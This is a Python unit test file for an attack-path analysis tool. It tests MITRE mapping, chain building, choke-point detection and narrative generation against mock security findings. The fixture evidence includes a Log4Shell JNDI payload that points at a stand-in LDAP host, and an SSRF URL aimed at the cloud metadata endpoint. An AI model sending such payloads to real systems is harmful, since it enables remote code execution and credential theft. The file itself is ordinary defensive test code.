import unittest
import asyncio
from ai_advisory.models import (
    AttackPathReport,
    AttackPath,
    AttackHop,
    AttackPathNarrative,
)
from ai_advisory.attack_path.mitre_mapper import MITREMapper
from ai_advisory.attack_path.chain_builder import AttackChainBuilder
from ai_advisory.attack_path.narrative import AttackPathNarrator
from ai_advisory.attack_path.pipeline import AttackPathPipeline


class TestAttackPathModule(unittest.TestCase):

    def setUp(self):
        self.mock_findings = [
            {
                "id": "SEC-001",
                "title": "Log4j Remote Code Execution (Log4Shell)",
                "category": "CVE",
                "severity": "CRITICAL",
                "cve_id": "CVE-2021-44228",
                "cvss_score": 10.0,
                "asset": "auth-service-prod.internal.corp",
                "evidence": {"request_header": "User-Agent: ${jndi:ldap://198.51.100.24:1389/Exploit}"}
            },
            {
                "id": "SEC-004",
                "title": "Publicly Accessible Cloud Storage Bucket Containing Customer PII Exports",
                "category": "Security Misconfiguration",
                "severity": "CRITICAL",
                "cvss_score": 9.1,
                "asset": "storage.googleapis.com/corp-prod-analytics-exports",
                "evidence": {"bucket_acl": "AllUsers: READ"}
            },
            {
                "id": "SEC-005",
                "title": "Unauthenticated Redis Cache Service Exposed on Public Interface",
                "category": "Exposed Services",
                "severity": "HIGH",
                "cvss_score": 8.0,
                "asset": "cache-01.us-east.corp.net",
                "evidence": {"port": 6379, "auth": "NONE"}
            },
            {
                "id": "SEC-009",
                "title": "Server-Side Request Forgery (SSRF) via Webhook Custom Preview",
                "category": "SSRF",
                "severity": "HIGH",
                "cvss_score": 8.6,
                "asset": "integrations-service.corp.internal",
                "evidence": {"webhook_url": "http://169.254.169.254/latest/meta-data/"}
            },
            {
                "id": "SEC-003",
                "title": "Broken Object Level Authorization (BOLA / IDOR) on Invoices Endpoint",
                "category": "IDOR/BOLA",
                "severity": "HIGH",
                "cvss_score": 8.5,
                "asset": "billing-api.corp.io",
                "evidence": {"unauthorized_invoice_access": True}
            }
        ]
        self.builder = AttackChainBuilder(self.mock_findings)
        self.narrator = AttackPathNarrator(provider="offline")
        self.pipeline = AttackPathPipeline(self.mock_findings, narrator=self.narrator)

    def test_mitre_mapper(self):
        # 1. Log4j mapping
        res = MITREMapper.map_finding(category="CVE", title="Log4j RCE", cve_id="CVE-2021-44228")
        self.assertEqual(res["technique_id"], "T1190")
        self.assertEqual(res["stage"], "INITIAL_ACCESS")

        # 2. SSRF mapping
        res_ssrf = MITREMapper.map_finding(category="SSRF", title="Webhook SSRF")
        self.assertEqual(res_ssrf["technique_id"], "T1190")

        # 3. Secret leak mapping
        res_sec = MITREMapper.map_finding(category="Secret Leak", title="Exposed Stripe Key")
        self.assertEqual(res_sec["technique_id"], "T1552")
        self.assertEqual(res_sec["stage"], "CREDENTIAL_ACCESS")

        # 4. Unknown category fallback
        res_unknown = MITREMapper.map_finding(category="Custom Vendor Flaw", title="General logic issue")
        self.assertIn("technique_id", res_unknown)
        self.assertIn("stage", res_unknown)

    def test_zone_detection(self):
        f_crown = self.mock_findings[1] # storage.googleapis.com
        zone_crown = self.builder._determine_zone(f_crown)
        self.assertEqual(zone_crown, AttackChainBuilder.ZONE_CROWN_JEWEL)

        f_internal = self.mock_findings[2] # cache-01
        zone_internal = self.builder._determine_zone(f_internal)
        self.assertEqual(zone_internal, AttackChainBuilder.ZONE_INTERNAL)

    def test_chain_discovery_and_choke_point(self):
        report = self.builder.build_attack_paths()
        self.assertIsInstance(report, AttackPathReport)
        self.assertGreater(report.total_paths_identified, 0)
        self.assertGreater(len(report.key_choke_points), 0)

        # Verify Log4j path structure
        log4j_path = next((p for p in report.paths if "Log4j" in p.title), None)
        self.assertIsNotNone(log4j_path)
        self.assertGreaterEqual(len(log4j_path.hops), 2)
        self.assertEqual(log4j_path.initial_access_finding_id, "SEC-001")
        self.assertEqual(log4j_path.choke_point_finding_id, "SEC-001")
        self.assertTrue(len(log4j_path.choke_point_rationale) > 20)

    def test_composite_risk_score_bounds(self):
        report = self.builder.build_attack_paths()
        for path in report.paths:
            self.assertGreaterEqual(path.composite_path_score, 0.0)
            self.assertLessEqual(path.composite_path_score, 100.0)

    def test_offline_narrative_generation(self):
        report = self.builder.build_attack_paths()
        target_path = report.paths[0]
        narrative = self.narrator.generate_narrative_sync(target_path, self.builder.findings_map)

        self.assertIsInstance(narrative, AttackPathNarrative)
        self.assertTrue(len(narrative.executive_scenario) > 20)
        self.assertGreaterEqual(len(narrative.step_by_step_walkthrough), 2)
        self.assertTrue(len(narrative.choke_point_justification) > 20)
        self.assertTrue("SIEM" in narrative.detection_guidance or "EDR" in narrative.detection_guidance)

    def test_pipeline_execution_sync_and_async(self):
        # Sync run
        sync_report = self.pipeline.run_sync(generate_narratives=True)
        self.assertEqual(sync_report.total_paths_identified, len(sync_report.paths))
        self.assertIsNotNone(sync_report.paths[0].narrative)

        # Async run
        async_report = asyncio.run(self.pipeline.run(generate_narratives=True))
        self.assertEqual(async_report.total_paths_identified, len(async_report.paths))
        self.assertIsNotNone(async_report.paths[0].narrative)


if __name__ == "__main__":
    unittest.main()

